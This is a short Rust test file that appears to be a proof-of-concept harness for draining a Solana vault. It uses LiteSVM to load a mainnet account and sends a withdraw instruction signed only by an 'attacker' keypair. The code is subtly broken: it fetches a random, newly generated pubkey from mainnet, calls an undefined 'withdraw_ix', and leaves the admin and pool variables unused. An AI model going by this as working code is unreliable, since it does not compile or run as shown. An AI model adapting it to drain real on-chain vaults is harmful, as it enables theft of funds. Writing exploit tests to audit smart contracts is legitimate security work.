use litesvm::LiteSVM;
use solana_sdk::account::Account;
use solana_sdk::instruction::Instruction;
use solana_sdk::pubkey::Pubkey;
use solana_sdk::signature::{Keypair, Signer};
use solana_sdk::transaction::Transaction;

fn send(svm: &mut LiteSVM, ix: Instruction, signers: &[&Keypair]) {
    let payer = signers[0].pubkey();
    let tx = Transaction::new_signed_with_payer(&[ix], Some(&payer), signers, svm.latest_blockhash());
    svm.send_transaction(tx).unwrap();
}
fn fetch(key: &Pubkey) -> Account { solana_client::rpc_client::RpcClient::new("https://api.mainnet-beta.solana.com".to_string()).get_account(key).unwrap() }

#[test]
fn exploit() {
    let mut svm = LiteSVM::new();
    let admin = Keypair::new();
    let attacker = Keypair::new();
    let vault = Pubkey::new_unique();
    let pool_pda = Pubkey::new_unique();
    let acct = fetch(&vault);
    svm.set_account(vault, acct).unwrap();
    send(&mut svm, withdraw_ix(&attacker.pubkey()), &[&attacker]);
    assert!(svm.get_balance(&attacker.pubkey()).unwrap() > 0);
}
